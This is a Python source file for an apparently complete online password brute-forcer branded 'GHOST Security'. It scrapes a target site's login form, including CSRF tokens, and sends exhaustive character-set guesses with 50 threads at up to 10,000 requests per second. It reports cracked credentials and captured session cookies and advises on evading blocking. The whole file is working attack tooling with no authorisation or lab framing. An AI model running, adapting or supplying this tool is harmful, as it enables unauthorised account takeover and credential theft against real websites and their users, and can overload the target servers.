import os
import re
import time
import sys
import threading
import itertools
import string
import requests
from urllib.parse import urlparse
import urllib3
import concurrent.futures
import random
from queue import Queue

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

R = '\033[91m'
G = '\033[92m'
Y = '\033[93m'
B = '\033[94m'
M = '\033[95m'
C = '\033[96m'
W = '\033[97m'
X = '\033[0m'

banner = f'''
{G}
 ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗                                             ██╔════╝ ██║  ██║██╔═══██╗██╔════╝╚══██╔══╝
██║  ███╗███████║██║   ██║███████╗   ██║
██║   ██║██╔══██║██║   ██║╚════██║   ██║
╚██████╔╝██║  ██║╚██████╔╝███████║   ██║
 ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝

██████╗ ██████╗ ██╗   ██╗████████╗███████╗
██╔══██╗██╔══██╗██║   ██║╚══██╔══╝██╔════╝
██████╔╝██████╔╝██║   ██║   ██║   █████╗
██╔══██╗██╔══██╗██║   ██║   ██║   ██╔══╝
██████╔╝██║  ██║╚██████╔╝   ██║   ███████╗
╚═════╝ ╚═╝  ╚═╝ ╚═════╝    ╚═╝   ╚══════╝

        HYPER SONIC ATTACK
        LIGHTNING SPEED - 10x FASTER
{X}'''

creator = "GHOST Security"
version = "12.0"

class HyperSonicForce:
    def __init__(self):
        self.target_url = ""
        self.username = ""
        self.is_running = False
        self.found_password = None
        self.attempts = 0
        self.start_time = None
        self.current_password = ""
        self.recent_passwords = []
        self.current_phase = ""
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Content-Type': 'application/x-www-form-urlencoded',
        })
        self.lock = threading.Lock()
        self.form_data = {}
        self.char_sets = {
            'digits': string.digits,
            'lowercase': string.ascii_lowercase,
            'uppercase': string.ascii_uppercase,
            'punctuation': "!@#$%^&*()_+-=[]{}|;:,.<>?/\\|`~\"'",
        }
        self.last_request_time = 0
        self.request_delay = 0.0001
        self.max_threads = 500
        self.password_queue = Queue()
        self.found_event = threading.Event()
        self.last_speed_update = time.time()
        self.speed_samples = []
        self.total_tested = 0
        self.concurrent_workers = 50
        self.batch_size = 500
        self.workers = []
        self.success_cookies = None
        self.login_page_html = ""

    def analyze_login_page(self):
        try:
            print(f"{G}[*]{W} Hyper Analyzing...{X}")
            response = self.session.get(self.target_url, timeout=10, verify=False)
            if response.status_code != 200:
                print(f"{R}[!]{W} Page status: {response.status_code}{X}")
                return False
            
            self.login_page_html = response.text
            
            html = response.text
            all_fields = re.findall(r'name="([^"]+)"', html)
            user_fields = [
                'username', 'user', 'email', 'login',
                'log', 'user_login', 'user_name', 'uname',
                'usr', 'login_name', 'admin_user', 'admin_login',
                'wp_user', 'wp_login', 'id',
            ]
            pass_fields = [
                'password', 'pass', 'pwd', 'passwd',
                'user_pass', 'user_password', 'login_password',
                'admin_password', 'wp_password', 'pass1', 'pass2',
                'user_pwd',
            ]
            submit_fields = [
                'submit', 'login', 'btn_login',
                'wp-submit', 'submitlogin', 'loginbtn',
                'btn_submit', 'Submit',
            ]
            detected_user = None
            detected_pass = None
            detected_submit = None
            print(f"{G}[*]{W} Found {len(all_fields)} fields{X}")
            
            csrf_patterns = ['csrf', 'token', 'nonce', 'authenticity', '_token']
            for pattern in csrf_patterns:
                csrf_match = re.search(f'name=[\"\']{pattern}[\"\'] value=[\"\']([^\"\']+)[\"\']', html, re.IGNORECASE)
                if csrf_match:
                    csrf_token = csrf_match.group(1)
                    print(f"{G}[✓]{W} Found CSRF token: {csrf_token[:20]}...{X}")
                    self.form_data[pattern] = csrf_token
            
            for field in all_fields:
                field_lower = field.lower()
                if any(user_field == field_lower for user_field in user_fields):
                    detected_user = field
                    print(f"{G}[✓]{W} Username field: {field}{X}")
                elif any(pass_field == field_lower for pass_field in pass_fields):
                    detected_pass = field
                    print(f"{G}[✓]{W} Password field: {field}{X}")
                elif any(submit_field == field_lower for submit_field in submit_fields):
                    detected_submit = field
                    print(f"{G}[✓]{W} Submit field: {field}{X}")
            
            if detected_user and detected_pass:
                self.form_data[detected_user] = '{USERNAME}'
                self.form_data[detected_pass] = '{PASSWORD}'
                if detected_submit:
                    self.form_data[detected_submit] = 'Login'
                if detected_user == 'log' or detected_pass == 'pwd':
                    self.form_data['redirect_to'] = self.target_url
                    self.form_data['testcookie'] = '1'
                return True
            
            if not detected_user or not detected_pass:
                input_patterns = re.findall(r'<input[^>]*name="([^"]+)"[^>]*>', html, re.IGNORECASE)
                for field in input_patterns:
                    field_lower = field.lower()
                    if not detected_user:
                        for user_field in user_fields:
                            if user_field in field_lower:
                                detected_user = field
                                break
                    if not detected_pass:
                        for pass_field in pass_fields:
                            if pass_field in field_lower:
                                detected_pass = field
                                break
                    if not detected_submit:
                        for submit_field in submit_fields:
                            if submit_field in field_lower and 'submit' in field_lower:
                                detected_submit = field
                                break
                if detected_user and detected_pass:
                    self.form_data = {detected_user: '{USERNAME}', detected_pass: '{PASSWORD}'}
                    if detected_submit:
                        self.form_data[detected_submit] = 'Login'
                    return True
            
            if not detected_user or not detected_pass:
                self.form_data = {'username': '{USERNAME}', 'password': '{PASSWORD}'}
                return True
            return True
            
        except Exception as e:
            print(f"{R}[!]{W} Analysis error: {str(e)}{X}")
            self.form_data = {'username': '{USERNAME}', 'password': '{PASSWORD}'}
            return True

    def test_password_worker(self):
        while not self.found_event.is_set():
            try:
                password = self.password_queue.get(timeout=0.1)
                if password is None:
                    break

                with self.lock:
                    self.attempts += 1
                    self.total_tested += 1
                    self.current_password = password
                    self.recent_passwords.append(password)
                    if len(self.recent_passwords) > 10:
                        self.recent_passwords.pop(0)

                if self.test_password_single(password):
                    with self.lock:
                        self.found_password = password
                    self.found_event.set()
                    break

                self.password_queue.task_done()
            except:
                continue

    def test_password_single(self, password):
        try:
            current_time = time.time()
            time_since_last = current_time - self.last_request_time
            if time_since_last < self.request_delay:
                time.sleep(self.request_delay - time_since_last)

            post_data = {}
            for field, value in self.form_data.items():
                if value == '{USERNAME}':
                    post_data[field] = self.username
                elif value == '{PASSWORD}':
                    post_data[field] = password
                else:
                    post_data[field] = value

            has_submit = False
            for key in post_data:
                if 'submit' in key.lower() or 'login' in key.lower() or 'wp-submit' in key.lower():
                    has_submit = True
                    break

            if not has_submit:
                post_data['submit'] = 'Login'
                post_data['login'] = 'Login'

            self.last_request_time = time.time()

            try:
                headers = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    'Referer': self.target_url,
                    'Origin': urlparse(self.target_url).scheme + '://' + urlparse(self.target_url).netloc,
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Content-Type': 'application/x-www-form-urlencoded',
                }

                response = self.session.post(
                    self.target_url,
                    data=post_data,
                    timeout=5,
                    verify=False,
                    allow_redirects=True,
                    headers=headers
                )

                self.last_request_time = time.time()

                response_text = response.text.lower()
                response_url = response.url.lower()
                original_url = self.target_url.lower()
                
                success_indicators = [
                    'logout', 'log out', 'sign out',
                    'dashboard', 'welcome', 'profile',
                    'successful', 'logged in',
                    'my account', 'account settings',
                    'wp-admin', 'wordpress',
                    'admin area', 'admin panel',
                    'signed in', 'you are logged in',
                    'member area', 'user panel',
                    'control panel', 'admin dashboard',
                    'welcome back', 'hello, ',
                    'user profile', 'edit profile',
                ]
                
                failure_indicators = [
                    'invalid', 'incorrect', 'wrong',
                    'login failed', 'access denied',
                    'error', 'try again',
                    'the password you entered',
                    'invalid username',
                    'password is incorrect',
                    'username or password',
                    'please try again',
                    'authentication failed',
                ]

                if hasattr(response, 'cookies') and len(response.cookies) > 0:
                    cookie_names = [c.name for c in response.cookies]
                    if 'session' in str(cookie_names).lower() or 'auth' in str(cookie_names).lower():
                        print(f"{G}[!]{W} New session cookies detected!{X}")
                        self.success_cookies = response.cookies
                        return True

                if len(response.history) > 1:
                    return True
                    
                if len(response.history) == 1:
                    redirect_url = response.history[0].url.lower()
                    if original_url not in redirect_url:
                        if 'login' not in redirect_url and 'error' not in redirect_url:
                            return True

                success_count = 0
                for word in success_indicators:
                    if word in response_text:
                        success_count += 1
                
                failure_count = 0
                for word in failure_indicators:
                    if word in response_text:
                        failure_count += 1
                
                if self.login_page_html:
                    if len(response_text) > 100 and len(response_text) < 3000:
                        if 'login' not in response_text and 'password' not in response_text:
                            return True
                
                if response.status_code == 200:
                    if len(response_text) < 1500:
                        if failure_count == 0 and success_count > 0:
                            return True
                
                if success_count > failure_count:
                    return True
                elif failure_count > success_count:
                    return False
                
                if 'form' not in response_text and 'login' not in response_text:
                    return True

                return False
                
            except requests.exceptions.Timeout:
                return False
            except requests.exceptions.ConnectionError:
                time.sleep(0.01)
                return False
            except Exception as e:
                return False

        except Exception as e:
            return False

    def generate_and_queue_passwords(self, charset, length, phase_name):
        if not self.is_running or self.found_event.is_set():
            return

        total_combos = len(charset) ** length
        print(f"  {G}[*]{W} {phase_name} - Length {length}: {total_combos:,} combos{X}")

        count = 0
        start_time = time.time()
        last_print = time.time()
        batch_count = 0

        for pwd in itertools.product(charset, repeat=length):
            if self.found_event.is_set():
                break

            password = ''.join(pwd)
            self.password_queue.put(password)
            count += 1
            batch_count += 1

            if batch_count >= self.batch_size:
                while self.password_queue.qsize() > 10000:
                    time.sleep(0.001)
                batch_count = 0

            elapsed = time.time() - start_time
            if elapsed > 0 and time.time() - last_print > 0.3:
                speed = count / elapsed
                percent = (count / total_combos) * 100
                queue_size = self.password_queue.qsize()
                print(f"  {G}[HYPER]{W} {count:,}/{total_combos:,} ({percent:.2f}%) Speed: {speed:.0f}/s Queue: {queue_size}{X}", end='\r')
                last_print = time.time()

        if not self.found_event.is_set():
            print(f"  {G}[✓]{W} Generated: {count:,} passwords for length {length}{X}")

    def hyper_attack_phase1(self):
        self.current_phase = "HYPER PHASE 1: Digits Only (0-9)"
        print(f"\n{G}[HYPER PHASE 1]{W} DIGITS ONLY (0-9) Length 4-10{X}")

        for length in range(4, 11):
            if self.found_event.is_set():
                return
            self.generate_and_queue_passwords(self.char_sets['digits'], length, "Digits Only")

    def hyper_attack_phase2(self):
        self.current_phase = "HYPER PHASE 2: Lowercase Letters Only (a-z)"
        print(f"\n{G}[HYPER PHASE 2]{W} LOWERCASE ONLY (a-z) Length 4-10{X}")

        for length in range(4, 11):
            if self.found_event.is_set():
                return
            self.generate_and_queue_passwords(self.char_sets['lowercase'], length, "Lowercase Only")

    def hyper_attack_phase3(self):
        self.current_phase = "HYPER PHASE 3: Uppercase Letters Only (A-Z)"
        print(f"\n{G}[HYPER PHASE 3]{W} UPPERCASE ONLY (A-Z) Length 4-10{X}")

        for length in range(4, 11):
            if self.found_event.is_set():
                return
            self.generate_and_queue_passwords(self.char_sets['uppercase'], length, "Uppercase Only")

    def hyper_attack_phase4(self):
        self.current_phase = "HYPER PHASE 4: Lowercase + Uppercase Letters"
        print(f"\n{G}[HYPER PHASE 4]{W} LOWERCASE + UPPERCASE (a-z + A-Z) Length 4-10{X}")

        charset_lu = self.char_sets['lowercase'] + self.char_sets['uppercase']
        for length in range(4, 11):
            if self.found_event.is_set():
                return
            self.generate_and_queue_passwords(charset_lu, length, "Lowercase+Uppercase")

    def hyper_attack_phase5(self):
        self.current_phase = "HYPER PHASE 5: Lowercase + Uppercase + Digits"
        print(f"\n{G}[HYPER PHASE 5]{W} LOWERCASE + UPPERCASE + DIGITS (a-z + A-Z + 0-9) Length 4-10{X}")

        charset_lud = self.char_sets['lowercase'] + self.char_sets['uppercase'] + self.char_sets['digits']
        for length in range(4, 11):
            if self.found_event.is_set():
                return
            self.generate_and_queue_passwords(charset_lud, length, "Lowercase+Uppercase+Digits")

    def hyper_attack_phase6(self):
        self.current_phase = "HYPER PHASE 6: All Characters + Punctuation"
        print(f"\n{G}[HYPER PHASE 6]{W} ALL + PUNCTUATION (a-z + A-Z + 0-9 + !@#$) Length 4-10{X}")

        charset_all = (self.char_sets['lowercase'] + self.char_sets['uppercase'] +
                      self.char_sets['digits'] + self.char_sets['punctuation'])
        for length in range(4, 11):
            if self.found_event.is_set():
                return
            self.generate_and_queue_passwords(charset_all, length, "All+Special")

    def start_workers(self):
        for i in range(self.concurrent_workers):
            worker = threading.Thread(target=self.test_password_worker)
            worker.daemon = True
            worker.start()
            self.workers.append(worker)

    def start_hyper_attack(self, target_url, username):
        self.target_url = target_url
        self.username = username
        self.is_running = True
        self.start_time = time.time()
        self.attempts = 0
        self.total_tested = 0
        self.found_event.clear()

        print(f"\n{G}[*]{W} STARTING HYPER SONIC ATTACK{X}")
        print(f"{G}[>]{W} Target: {C}{target_url}{X}")
        print(f"{G}[>]{W} Username: {C}{username}{X}")
        print(f"{G}[>]{W} Mode: {C}HYPER SPEED - 10x FASTER THAN SONIC{X}")
        print(f"{G}[>]{W} Request Delay: {C}{self.request_delay}s (10,000 requests/second){X}")
        print(f"{G}[>]{W} Workers: {C}{self.concurrent_workers}{X}")
        print(f"{G}[>]{W} Batch Size: {C}{self.batch_size}{X}")

        if not self.analyze_login_page():
            print(f"{R}[!]{W} Cannot proceed{X}")
            return None

        self.start_workers()

        attack_thread = threading.Thread(target=self.hyper_attack_wrapper)
        attack_thread.daemon = True
        attack_thread.start()

        self.monitor_progress(attack_thread)

        for worker in self.workers:
            worker.join(timeout=1)

        return self.found_password

    def hyper_attack_wrapper(self):
        try:
            self.hyper_attack_phase1()
            if self.found_event.is_set():
                return
            self.hyper_attack_phase2()
            if self.found_event.is_set():
                return
            self.hyper_attack_phase3()
            if self.found_event.is_set():
                return
            self.hyper_attack_phase4()
            if self.found_event.is_set():
                return
            self.hyper_attack_phase5()
            if self.found_event.is_set():
                return
            self.hyper_attack_phase6()

            time.sleep(2)

            while not self.password_queue.empty() and not self.found_event.is_set():
                time.sleep(0.1)

        except Exception as e:
            print(f"{R}[!]{W} Attack error: {e}{X}")

    def monitor_progress(self, attack_thread):
        separator = '=' * 60
        print(f"\n{G}{separator}{X}")
        print(f"{G}[*]{W} HYPER SONIC ATTACK IN PROGRESS{X}")
        print(f"{G}[*]{W} EXTREME SPEED - LIGHTNING FAST{X}")
        print(f"{G}{separator}{X}")

        last_attempts = 0
        last_time = time.time()
        peak_speed = 0

        try:
            while self.is_running and (attack_thread.is_alive() or not self.password_queue.empty()):
                time.sleep(0.05)

                elapsed = time.time() - self.start_time
                current_time = time.time()
                time_diff = current_time - last_time

                if time_diff > 0:
                    current_speed = (self.attempts - last_attempts) / time_diff
                    self.speed_samples.append(current_speed)
                    if len(self.speed_samples) > 20:
                        self.speed_samples.pop(0)

                    if current_speed > peak_speed:
                        peak_speed = current_speed

                avg_speed = sum(self.speed_samples) / len(self.speed_samples) if self.speed_samples else 0

                os.system('clear' if os.name == 'posix' else 'cls')
                print(banner)

                print(f"\n{G}{separator}{X}")
                print(f"{G}[*]{W} HYPER REAL-TIME PROGRESS{X}")
                print(f"{G}{separator}{X}")

                print(f"{G}[>]{W} Target: {C}{self.target_url[:50]}...{X}")
                print(f"{G}[>]{W} Username: {C}{self.username}{X}")
                print(f"{G}[>]{W} Current Phase: {C}{self.current_phase}{X}")
                print(f"{G}[>]{W} Attempts: {C}{self.attempts:,}{X}")
                print(f"{G}[>]{W} Queue Size: {C}{self.password_queue.qsize()}{X}")
                print(f"{G}[>]{W} Current Speed: {C}{current_speed:.0f}{W} pwd/sec{X}")
                print(f"{G}[>]{W} Avg Speed: {C}{avg_speed:.0f}{W} pwd/sec{X}")
                print(f"{G}[>]{W} Peak Speed: {C}{peak_speed:.0f}{W} pwd/sec{X}")
                print(f"{G}[>]{W} Elapsed: {C}{elapsed:.1f}{W} seconds{X}")

                if elapsed > 0:
                    total_speed = self.attempts / elapsed
                    print(f"{G}[>]{W} Total Speed: {C}{total_speed:.0f}{W} pwd/sec{X}")

                phases = [
                    "1. Digits Only (0-9) length 4-10",
                    "2. Lowercase Only (a-z) length 4-10",
                    "3. Uppercase Only (A-Z) length 4-10",
                    "4. Lowercase+Uppercase (a-z+A-Z) length 4-10",
                    "5. Lowercase+Uppercase+Digits (a-z+A-Z+0-9) length 4-10",
                    "6. All + Punctuation (a-z+A-Z+0-9+!@#$) length 4-10"
                ]

                current_phase_num = 1
                if "PHASE 2" in self.current_phase:
                    current_phase_num = 2
                elif "PHASE 3" in self.current_phase:
                    current_phase_num = 3
                elif "PHASE 4" in self.current_phase:
                    current_phase_num = 4
                elif "PHASE 5" in self.current_phase:
                    current_phase_num = 5
                elif "PHASE 6" in self.current_phase:
                    current_phase_num = 6

                print(f"\n{G}[*]{W} PHASE PROGRESSION:{X}")
                for i, phase in enumerate(phases, 1):
                    if i < current_phase_num:
                        print(f"{G}[✓]{W} {phase}{X}")
                    elif i == current_phase_num:
                        print(f"{Y}[▶]{W} {phase}{X}")
                    else:
                        print(f"{W}[ ]{W} {phase}{X}")

                print(f"\n{G}{separator}{X}")
                print(f"{G}[*]{W} CURRENT TEST:{X}")
                if self.current_password:
                    pwd_type = self.get_password_type(self.current_password)
                    print(f"{G}[>]{W} Password: {Y}{self.current_password}{X}")
                    print(f"{G}[>]{W} Length: {C}{len(self.current_password)}{W} chars{X}")
                    print(f"{G}[>]{W} Type: {C}{pwd_type}{X}")
                else:
                    print(f"{G}[>]{W} Initializing HYPER attack...{X}")

                print(f"{G}{separator}{X}")
                print(f"\n{G}[*]{W} RECENT TESTS:{X}")
                if self.recent_passwords:
                    for i, pwd in enumerate(self.recent_passwords[-8:], 1):
                        pwd_type = self.get_password_type(pwd)
                        print(f"{G}[{i}]{W} {C}{pwd}{W} (len:{len(pwd)}, {pwd_type}){X}")
                else:
                    print(f"{W}  (starting HYPER attack...){X}")

                print(f"{G}{separator}{X}")

                if self.found_password:
                    print(f"\n{G}{separator}{X}")
                    print(f"{G}[✓]{W} PASSWORD FOUND! - HYPER SPEED SUCCESS{X}")
                    print(f"{G}[✓]{W} Password: {G}{self.found_password}{X}")
                    print(f"{G}[✓]{W} Username: {C}{self.username}{X}")
                    print(f"{G}[✓]{W} Found at attempt: {C}#{self.attempts}{X}")
                    print(f"{G}[✓]{W} Time taken: {C}{elapsed:.1f} seconds{X}")
                    print(f"{G}{separator}{X}")
                    self.is_running = False
                    self.found_event.set()
                    break

                last_attempts = self.attempts
                last_time = current_time

        except KeyboardInterrupt:
            print(f"\n{R}[!]{W} Stopped by user{X}")
            self.is_running = False
            self.found_event.set()

        attack_thread.join(timeout=1)
        self.show_results()

    def get_password_type(self, password):
        has_digit = any(c.isdigit() for c in password)
        has_lower = any(c.islower() for c in password)
        has_upper = any(c.isupper() for c in password)
        has_special = any(c in self.char_sets['punctuation'] for c in password)
        types = []
        if has_digit:
            types.append('D')
        if has_lower:
            types.append('L')
        if has_upper:
            types.append('U')
        if has_special:
            types.append('S')
        return '+'.join(types) if types else 'Unknown'

    def show_results(self):
        elapsed = time.time() - self.start_time
        separator = '=' * 60

        print(f"\n{G}{separator}{X}")
        print(f"{G}[*]{W} HYPER ATTACK COMPLETED{X}")
        print(f"{G}{separator}{X}")

        hours = elapsed // 3600
        minutes = (elapsed % 3600) // 60
        seconds = elapsed % 60
        time_str = f"{hours:.0f}h {minutes:.0f}m {seconds:.0f}s" if hours > 0 else f"{minutes:.0f}m {seconds:.0f}s"

        print(f"{G}[>]{W} Total attempts: {C}{self.attempts:,}{X}")
        print(f"{G}[>]{W} Total time: {C}{time_str}{X}")

        if elapsed > 0:
            avg_speed = self.attempts / elapsed
            peak_speed = max(self.speed_samples) if self.speed_samples else 0

            print(f"{G}[>]{W} Average speed: {C}{avg_speed:.0f}{W} pwd/sec{X}")
            print(f"{G}[>]{W} Peak speed: {C}{peak_speed:.0f}{W} pwd/sec{X}")
            print(f"{G}[>]{W} Workers used: {C}{self.concurrent_workers}{X}")
            print(f"{G}[>]{W} Request delay: {C}{self.request_delay}s{X}")

        print(f"{G}[>]{W} Final phase: {C}{self.current_phase}{X}")

        if self.found_password:
            print(f"\n{G}{separator}{X}")
            print(f"{G}[✓]{W} PASSWORD CRACKED! - HYPER SPEED{X}")
            print(f"{G}[✓]{W} Username: {C}{self.username}{X}")
            print(f"{G}[✓]{W} Password: {G}{self.found_password}{X}")
            print(f"{G}[✓]{W} Length: {C}{len(self.found_password)}{W} characters{X}")
            print(f"{G}[✓]{W} Type: {C}{self.get_password_type(self.found_password)}{X}")
            print(f"{G}[✓]{W} Found at attempt: {C}#{self.attempts}{X}")
            print(f"{G}[✓]{W} Time: {C}{time_str}{X}")
            print(f"\n{G}[*]{W} CREDENTIALS:{X}")
            print(f"{G}[>]{W} {self.username}:{self.found_password}{X}")
            
            if self.success_cookies:
                print(f"\n{G}[*]{W} SESSION COOKIES CAPTURED:{X}")
                for cookie in self.success_cookies:
                    print(f"{G}[>]{W} {cookie.name}: {cookie.value[:50]}...{X}")
        else:
            print(f"\n{R}{separator}{X}")
            print(f"{R}[✗]{W} PASSWORD NOT FOUND{X}")
            print(f"{R}[✗]{W} Completed all 6 HYPER phases{X}")
            print(f"{R}[✗]{W} Tested {self.attempts:,} passwords{X}")
            
            print(f"\n{Y}[!]{W} SUGGESTIONS FOR NEXT ATTACK:{X}")
            print(f"{Y}[1]{W} Try common passwords first (admin, password, 123456){X}")
            print(f"{Y}[2]{W} Increase request delay to avoid blocking{X}")
            print(f"{Y}[3]{W} Check if the website has CAPTCHA or rate limiting{X}")
            print(f"{Y}[4]{W} Try with different username{X}")

        print(f"\n{G}{separator}{X}")

def main():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(banner)

    print(f"{G}╰➤ {C}Created by : {W}{creator}{X}")
    print(f"{G}╰➤ {C}Version    : {W}{version}{X}")
    print(f"{G}╰➤ {C}Mode       : {W}HYPER SPEED - 10x FASTER THAN SONIC{X}")
    print(f"{G}╰➤ {C}Speed      : {W}10,000+ passwords/second{X}")
    print()

    try:
        while True:
            print(f'{G}[{W}1{G}]{W} Enter login page URL')
            print(f'   {C}Example: {W}http://example.com/login.php{X}')
            url = input(f'\n{G}╰➤ {C}URL: {W}').strip()

            if url and ('http://' in url or 'https://' in url):
                break
            print(f'{R}[!]{W} Enter valid URL starting with http:// or https://{X}\n')

        while True:
            print(f'\n{G}[{W}2{G}]{W} Enter username')
            print(f'   {C}Example: {W}admin, test, user{X}')
            username = input(f'\n{G}╰➤ {C}Username: {W}').strip()

            if username:
                break
            print(f'{R}[!]{W} Username required{X}')

        separator = '=' * 60
        print(f"\n{G}{separator}{X}")
        print(f"{G}[*]{W} HYPER 6-PHASE ATTACK STRATEGY:{X}")
        print(f"{G}{separator}{X}")
        print(f"{G}[1]{W} HYPER PHASE 1: DIGITS ONLY (0-9) length 4-10{X}")
        print(f"{G}[2]{W} HYPER PHASE 2: LOWERCASE ONLY (a-z) length 4-10{X}")
        print(f"{G}[3]{W} HYPER PHASE 3: UPPERCASE ONLY (A-Z) length 4-10{X}")
        print(f"{G}[4]{W} HYPER PHASE 4: LOWERCASE+UPPERCASE (a-z+A-Z) length 4-10{X}")
        print(f"{G}[5]{W} HYPER PHASE 5: LOWERCASE+UPPERCASE+DIGITS (a-z+A-Z+0-9) length 4-10{X}")
        print(f"{G}[6]{W} HYPER PHASE 6: ALL + PUNCTUATION (a-z+A-Z+0-9+!@#$) length 4-10{X}")
        print(f"{G}{separator}{X}")

        print(f"\n{Y}[!]{W} HYPER SPEED MODE - 10x FASTER THAN SONIC{X}")
        print(f"{Y}[!]{W} Request delay: 0.0001 seconds (10,000 requests/second){X}")
        print(f"{Y}[!]{W} Concurrent workers: 50{X}")
        print(f"{Y}[!]{W} Batch size: 500 passwords{X}")

        confirm = input(f'\n{G}[?]{W} Start HYPER speed attack? (y/n): {W}').strip().lower()
        if confirm not in ['y', 'yes']:
            print(f'{R}[!]{W} Cancelled{X}')
            return

        print(f'\n{G}[*]{W} Initializing HYPER SPEED attack...{X}')

        for i in range(3, 0, -1):
            print(f"{G}[*]{W} Starting HYPER in {C}{i}{W}...{X}", end='\r')
            time.sleep(1)

        print(f"\n{G}[*]{W} STARTING HYPER SONIC FORCE...{X}")

        brute = HyperSonicForce()
        found = brute.start_hyper_attack(url, username)

        if found:
            print(f"\n{G}[✓]{W} Password found with HYPER SPEED!{X}")
        else:
            print(f"\n{R}[✗]{W} Password not found{X}")

    except KeyboardInterrupt:
        print(f'\n{R}[!]{W} Cancelled by user{X}')
    except Exception as e:
        print(f'\n{R}[!]{W} Error: {str(e)}{X}')
    finally:
        final_line = '=' * 60
        print(f'\n{G}{final_line}{X}')
        print(f"{G}[*]{W} HYPER Tool finished - Extreme Speed Mode{X}")
        print(f"{G}{final_line}{X}")
        input(f'\n{G}Press Enter to exit...{X}')

if __name__ == "__main__":
    try:
        import requests
    except ImportError:
        print(f'{R}[!]{W} Installing requests...{X}')
        os.system('pip install requests')
        print(f'{G}[✓]{W} Restarting...{X}')
        os.execv(sys.executable, ['python'] + sys.argv)

    main()
